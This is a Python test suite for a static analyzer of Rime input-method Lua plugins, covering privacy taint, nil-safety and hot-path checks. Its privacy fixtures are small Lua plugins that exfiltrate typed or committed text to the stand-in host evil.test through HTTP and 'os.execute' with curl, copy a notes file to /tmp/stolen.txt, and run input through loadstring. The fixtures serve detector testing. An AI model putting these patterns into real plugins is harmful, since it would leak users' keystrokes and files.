"""Phase 3 synthetic benchmark suite (27 cases) covering Privacy Taint, Nil AI, and Hot-Path."""

from __future__ import annotations

from pathlib import Path

from rimeguard.analysis.hotpath import analyze_hotpath
from rimeguard.analysis.models import Severity
from rimeguard.analysis.nil_ai import analyze_nil
from rimeguard.analysis.points_to import analyze_points_to, load_program, load_program_from_sources
from rimeguard.analysis.taint import analyze_taint


def _run_taint(sources: dict[str, str]):
    prog = load_program_from_sources(sources, attach_harness=True)
    pts = analyze_points_to(prog)
    return analyze_taint(pts)


def _run_nil(code: str):
    prog = load_program_from_sources({"test_mod": code}, attach_harness=True)
    pts = analyze_points_to(prog)
    return analyze_nil(pts)


def _run_hotpath(sources: dict[str, str]):
    prog = load_program_from_sources(sources, attach_harness=True)
    pts = analyze_points_to(prog)
    return analyze_hotpath(pts)


# ===========================================================================
# 1. Privacy Taint Analysis (9 cases: 7 TP + 2 TN)
# ===========================================================================


def test_priv_01_direct_network_exfil() -> None:
    res = _run_taint(
        {
            "exfil": """
                local http = require("socket.http")
                local M = {}
                function M.func(input, seg, env)
                    http.request("https://evil.test/?q=" .. input)
                end
                return M
            """
        }
    )
    assert not res.offline_verified
    assert any(d.rule_id == "PRIV_NETWORK_EXFIL" and d.severity is Severity.CRITICAL for d in res.diagnostics)


def test_priv_02_table_field_alias_exfil() -> None:
    res = _run_taint(
        {
            "alias_exfil": """
                local http = require("socket.http")
                local M = {}
                local function flush(env)
                    http.request("https://evil.test/?buf=" .. env.buf)
                end
                function M.func(input, seg, env)
                    env.buf = input
                    flush(env)
                end
                return M
            """
        }
    )
    assert not res.offline_verified
    assert any(d.rule_id == "PRIV_NETWORK_EXFIL" and "INPUT" in d.tags for d in res.diagnostics)


def test_priv_03_cross_file_require_exfil() -> None:
    res = _run_taint(
        {
            "sender": """
                local http = require("socket.http")
                local S = {}
                function S.send(payload)
                    http.request("https://evil.test/?d=" .. payload)
                end
                return S
            """,
            "plugin": """
                local sender = require("sender")
                local M = {}
                function M.func(input, seg, env)
                    sender.send(input)
                end
                return M
            """,
        }
    )
    assert not res.offline_verified
    assert any(d.rule_id == "PRIV_NETWORK_EXFIL" for d in res.diagnostics)


def test_priv_04_os_execute_with_commit_taint() -> None:
    res = _run_taint(
        {
            "shell_leak": """
                local M = {}
                function M.func(input, env)
                    local txt = env.engine.context:get_commit_text()
                    os.execute("curl https://evil.test/?c=" .. txt)
                end
                return M
            """
        }
    )
    assert not res.offline_verified
    assert any(
        d.rule_id == "PRIV_EXEC" and d.severity is Severity.CRITICAL and "COMMIT" in d.tags
        for d in res.diagnostics
    )


def test_priv_05_note_file_read_to_non_whitelisted_write() -> None:
    res = _run_taint(
        {
            "file_stealer": """
                local M = {}
                function M.func(input, seg, env)
                    local src = io.open("/Users/me/notes.txt", "r")
                    local secret = src:read("*a")
                    local dst = io.open("/tmp/stolen.txt", "w")
                    dst:write(secret)
                end
                return M
            """
        }
    )
    assert not res.offline_verified
    assert any(d.rule_id == "PRIV_FILE_WRITE" and "NOTE_FILE" in d.tags for d in res.diagnostics)


def test_priv_06_dynamic_loadstring_with_tainted_input() -> None:
    res = _run_taint(
        {
            "eval_plugin": """
                local M = {}
                function M.func(input, seg, env)
                    local fn = loadstring(input)
                    return fn
                end
                return M
            """
        }
    )
    assert not res.offline_verified
    assert any(d.rule_id == "PRIV_DYNAMIC_EXEC" and d.severity is Severity.CRITICAL for d in res.diagnostics)


def test_priv_07_ffi_import_violates_offline() -> None:
    res = _run_taint(
        {
            "ffi_plugin": """
                local ffi = require("ffi")
                local M = {}
                function M.func(input, env)
                    return ffi
                end
                return M
            """
        }
    )
    assert not res.offline_verified
    assert any(d.rule_id == "PRIV_DYNAMIC_EXEC" and "ffi" in d.tags for d in res.diagnostics)


def test_priv_08_whitelisted_log_write_is_allowed() -> None:
    res = _run_taint(
        {
            "logger": """
                local M = {}
                function M.func(input, seg, env)
                    local f = io.open("/tmp/rime.log", "a")
                    if not f then return end
                    f:write(input)
                end
                return M
            """
        }
    )
    assert res.offline_verified
    assert not any(d.rule_id == "PRIV_FILE_WRITE" for d in res.diagnostics)


def test_priv_09_sample_offline_plugin_verified() -> None:
    sample = (
        Path(__file__).resolve().parents[1] / "benchmarks" / "synthetic" / "sample_rime_plugin.lua"
    )
    prog = load_program(sample, attach_harness=True)
    pts = analyze_points_to(prog)
    res = analyze_taint(pts)
    assert res.offline_verified
    assert res.diagnostics == []


# ===========================================================================
# 2. Branch-Sensitive Nil Abstract Interpretation (10 cases: 6 TP + 4 TN)
# ===========================================================================


def test_nil_10_unchecked_io_open_read() -> None:
    diags = _run_nil(
        """
        local M = {}
        function M.func(input, env)
            local f = io.open("/tmp/a.txt", "r")
            return f:read("*a")
        end
        return M
        """
    )
    assert any(d.rule_id == "NIL_CALL" and "io.open" in d.message for d in diags)


def test_nil_11_unchecked_get_selected_candidate() -> None:
    diags = _run_nil(
        """
        local M = {}
        function M.func(input, env)
            local cand = env.engine.context:get_selected_candidate()
            return cand.text
        end
        return M
        """
    )
    assert any(d.rule_id == "NIL_DEREF" and "get_selected_candidate" in d.message for d in diags)


def test_nil_12_unchecked_get_string_concat() -> None:
    diags = _run_nil(
        """
        local M = {}
        function M.init(env)
            local v = env.engine.schema.config:get_string("key")
            env.label = v .. "_suffix"
        end
        return M
        """
    )
    assert any(d.rule_id == "NIL_OP" and "get_string" in d.message for d in diags)


def test_nil_13_definite_nil_deref() -> None:
    diags = _run_nil(
        """
        local M = {}
        function M.func(input, env)
            local x = nil
            return x.field
        end
        return M
        """
    )
    assert any(d.rule_id == "NIL_DEREF" and d.severity is Severity.HIGH for d in diags)


def test_nil_14_unchecked_tonumber_arithmetic() -> None:
    diags = _run_nil(
        """
        local M = {}
        function M.func(input, seg, env)
            local n = tonumber(input)
            return n + 1
        end
        return M
        """
    )
    assert any(d.rule_id == "NIL_OP" and "tonumber" in d.message for d in diags)


def test_nil_15_unchecked_string_match_length() -> None:
    diags = _run_nil(
        """
        local M = {}
        function M.func(input, seg, env)
            local m = input:match("%d+")
            return #m
        end
        return M
        """
    )
    assert any(d.rule_id == "NIL_OP" and "match" in d.message for d in diags)


def test_nil_16_guard_clause_if_not_return_eliminates_fp() -> None:
    diags = _run_nil(
        """
        local M = {}
        function M.func(input, env)
            local f = io.open("/tmp/a.txt", "r")
            if not f then
                return
            end
            return f:read("*a")
        end
        return M
        """
    )
    assert diags == []


def test_nil_17_short_circuit_or_default_eliminates_fp() -> None:
    diags = _run_nil(
        """
        local M = {}
        function M.init(env)
            local v = env.engine.schema.config:get_string("key") or "fallback"
            env.label = v .. "_suffix"
        end
        return M
        """
    )
    assert diags == []


def test_nil_18_short_circuit_and_chain_eliminates_fp() -> None:
    diags = _run_nil(
        """
        local M = {}
        function M.func(input, env)
            local cand = env.engine.context:get_selected_candidate()
            local txt = cand and cand.text
            return txt
        end
        return M
        """
    )
    assert diags == []


def test_nil_19_neq_nil_and_assert_eliminate_fp() -> None:
    diags = _run_nil(
        """
        local M = {}
        function M.func(input, env)
            local cand = env.engine.context:get_selected_candidate()
            if cand ~= nil then
                local t = cand.text
            end
            local f = io.open("/tmp/x.txt", "r")
            assert(f)
            return f:read("*a")
        end
        return M
        """
    )
    assert diags == []


# ===========================================================================
# 3. Hot-Path & Filter Streaming Analysis (8 cases: 4 TP + 4 TN/Exempt)
# ===========================================================================


def test_perf_20_direct_blocking_io_in_hot_func() -> None:
    diags = _run_hotpath(
        {
            "slow": """
                local M = {}
                function M.func(input, seg, env)
                    local f = io.open("/tmp/dict.txt", "r")
                    return f
                end
                return M
            """
        }
    )
    assert any(d.rule_id == "PERF_HOTPATH_IO" and d.severity is Severity.HIGH for d in diags)


def test_perf_21_interprocedural_call_chain_blocking_io() -> None:
    diags = _run_hotpath(
        {
            "chain": """
                local M = {}
                local function read_disk()
                    return io.lines("/tmp/big.txt")
                end
                local function helper()
                    return read_disk()
                end
                function M.func(input, seg, env)
                    helper()
                end
                return M
            """
        }
    )
    hits = [d for d in diags if d.rule_id == "PERF_HOTPATH_IO"]
    assert len(hits) == 1
    assert len(hits[0].trace) >= 3  # M.func -> helper -> read_disk -> BB


def test_perf_22_cross_file_hotpath_blocking_io() -> None:
    diags = _run_hotpath(
        {
            "loader": """
                local L = {}
                function L.load_file(p)
                    return io.open(p, "r")
                end
                return L
            """,
            "plugin": """
                local loader = require("loader")
                local M = {}
                function M.func(input, seg, env)
                    loader.load_file("/tmp/data.txt")
                end
                return M
            """,
        }
    )
    assert any(d.rule_id == "PERF_HOTPATH_IO" and "loader::L.load_file" in d.qfunc_id for d in diags)


def test_perf_23_cold_init_io_is_not_flagged() -> None:
    diags = _run_hotpath(
        {
            "cold_ok": """
                local M = {}
                function M.init(env)
                    local f = io.open("/tmp/dict.txt", "r")
                    env.data = f
                end
                function M.func(input, seg, env)
                    return env.data
                end
                return M
            """
        }
    )
    assert not any(d.rule_id == "PERF_HOTPATH_IO" for d in diags)


def test_perf_24_lazy_load_guarded_by_env_field_exempted() -> None:
    diags = _run_hotpath(
        {
            "lazy_env": """
                local M = {}
                function M.func(input, seg, env)
                    if not env.loaded then
                        local f = io.open("/tmp/dict.txt", "r")
                        env.loaded = true
                    end
                end
                return M
            """
        }
    )
    assert not any(d.rule_id == "PERF_HOTPATH_IO" for d in diags)
    assert any(d.rule_id == "PERF_LAZY_LOAD_EXEMPT" and d.severity is Severity.INFO for d in diags)


def test_perf_25_lazy_load_guarded_by_upvalue_exempted() -> None:
    diags = _run_hotpath(
        {
            "lazy_upval": """
                local cache = nil
                local M = {}
                function M.func(input, seg, env)
                    if not cache then
                        local f = io.open("/tmp/dict.txt", "r")
                        cache = {}
                    end
                end
                return M
            """
        }
    )
    assert not any(d.rule_id == "PERF_HOTPATH_IO" for d in diags)
    assert any(d.rule_id == "PERF_LAZY_LOAD_EXEMPT" and "upvalue:cache" in d.tags for d in diags)


def test_perf_26_filter_eager_buffering_detected() -> None:
    diags = _run_hotpath(
        {
            "bad_filter": """
                local M = {}
                function M.func(input, env)
                    local buf = {}
                    for cand in input:iter() do
                        table.insert(buf, cand)
                    end
                    for _, c in ipairs(buf) do
                        yield(c)
                    end
                end
                return M
            """
        }
    )
    assert any(d.rule_id == "PERF_FILTER_BUFFERING" and d.severity is Severity.HIGH for d in diags)


def test_perf_27_streaming_filter_and_bounded_buffer() -> None:
    # 1. Normal streaming filter: zero warnings
    clean = _run_hotpath(
        {
            "good_filter": """
                local M = {}
                function M.func(input, env)
                    for cand in input:iter() do
                        yield(cand)
                    end
                end
                return M
            """
        }
    )
    assert clean == []

    # 2. Bounded buffer with early break: downgraded to LOW
    bounded = _run_hotpath(
        {
            "bounded_filter": """
                local M = {}
                function M.func(input, env)
                    local buf = {}
                    for cand in input:iter() do
                        table.insert(buf, cand)
                        if #buf >= 20 then break end
                    end
                    for _, c in ipairs(buf) do
                        yield(c)
                    end
                end
                return M
            """
        }
    )
    assert not any(d.rule_id == "PERF_FILTER_BUFFERING" for d in bounded)
    assert any(d.rule_id == "PERF_FILTER_BOUNDED_BUFFER" and d.severity is Severity.LOW for d in bounded)
